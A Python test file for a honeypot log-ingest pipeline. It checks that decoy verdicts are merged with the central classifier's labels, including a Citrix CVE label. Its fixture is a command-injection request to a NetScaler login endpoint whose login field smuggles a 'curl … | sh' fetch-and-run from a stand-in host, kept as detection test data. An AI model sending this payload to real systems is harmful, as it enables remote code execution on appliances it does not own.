"""A decoy's verdict no longer switches the central classifier off at ingest.

Measured in the 2026-11-25 review: Telnet, NetScaler, Redis, Elasticsearch and the Kubernetes
decoy had carried no classifier label next to the decoy's own since 2026-11-18/19. The ingest
gave a row with a decoy verdict that verdict and nothing else; the CVE label on such a row had
only ever come from the nightly reprocess, and that runs only when the rules change and is
skipped whenever a rule change is applied as a targeted backfill. So whether an exploit row
named its CVE depended on when the last full reprocess happened to run.

The ingest now writes what the reprocess would write: the decoy's rows first, the classifier's
rows after them, and ``attack_types`` as the reprocess builds it — the sorted union.
"""

from __future__ import annotations

from honeylens.ingest.honeypot import _attack_hits

_CMDI = "POST /nf/auth/doAuthentication.do pitboss=1&login=NSPPE;curl http://192.0.2.1/x|sh"


def _rec(payload_meta: dict, verdict: dict | None) -> dict:
    return {
        "verdict": verdict,
        "metadata": payload_meta,
        "source": "honeypot-netscaler",
        "honeypot": "netscaler",
        "proto": "HTTP",
    }


def _verdict(attack_type: str, rule: str) -> dict:
    return {"attack_type": attack_type, "severity": "HIGH", "confidence": "high", "rules": [rule]}


def test_a_decoy_verdict_is_supplemented_by_the_classifier():
    rec = _rec({"dst_port": 443}, _verdict("ns-login-cmdi", "ns_login_cmdi"))

    attack_types, rows = _attack_hits(rec, _CMDI)

    assert rows[0] == ("ns-login-cmdi", "ns_login_cmdi", None, "HIGH", "high")
    assert ("APPLIANCE_EXPLOIT", "citrix_cve_2026_88771_pitboss_cmdi") in [r[:2] for r in rows]
    assert "APPLIANCE_EXPLOIT" in attack_types.split(",")
    assert "ns-login-cmdi" in attack_types.split(",")


def test_the_summary_is_the_sorted_union_the_reprocess_would_write():
    rec = _rec({"dst_port": 443}, _verdict("ns-login-cmdi", "ns_login_cmdi"))

    attack_types, rows = _attack_hits(rec, _CMDI)

    assert attack_types == ",".join(sorted({r[0] for r in rows}))


def test_classifier_rows_next_to_a_verdict_are_medium_confidence():
    rec = _rec({"dst_port": 443}, _verdict("ns-login-cmdi", "ns_login_cmdi"))

    _, rows = _attack_hits(rec, _CMDI)

    assert {r[4] for r in rows[1:]} == {"medium"}


def test_a_verdict_with_nothing_for_the_classifier_stands_as_before():
    rec = _rec({"dst_port": 23}, _verdict("CREDENTIAL_CAPTURE", "telnet_auth"))

    assert _attack_hits(rec, "hello") == (
        "CREDENTIAL_CAPTURE",
        [("CREDENTIAL_CAPTURE", "telnet_auth", None, "HIGH", "high")],
    )


def test_the_classifier_does_not_repeat_the_decoys_own_row():
    rec = _rec(
        {"dst_port": 443},
        _verdict("APPLIANCE_EXPLOIT", "citrix_cve_2026_88771_pitboss_cmdi"),
    )

    _, rows = _attack_hits(rec, _CMDI)

    pairs = [r[:2] for r in rows]
    assert pairs.count(("APPLIANCE_EXPLOIT", "citrix_cve_2026_88771_pitboss_cmdi")) == 1
    assert rows[0][4] == "high", "the decoy's own row keeps the decoy's confidence"


def test_a_classifier_failure_keeps_the_decoy_verdict(monkeypatch):
    import honeylens.ingest.honeypot as ingest

    def _boom(**_kw):
        raise RuntimeError("regex engine")

    monkeypatch.setattr(ingest, "classify_event_row", _boom)
    rec = _rec({"dst_port": 443}, _verdict("ns-login-cmdi", "ns_login_cmdi"))

    assert _attack_hits(rec, _CMDI) == (
        "ns-login-cmdi",
        [("ns-login-cmdi", "ns_login_cmdi", None, "HIGH", "high")],
    )
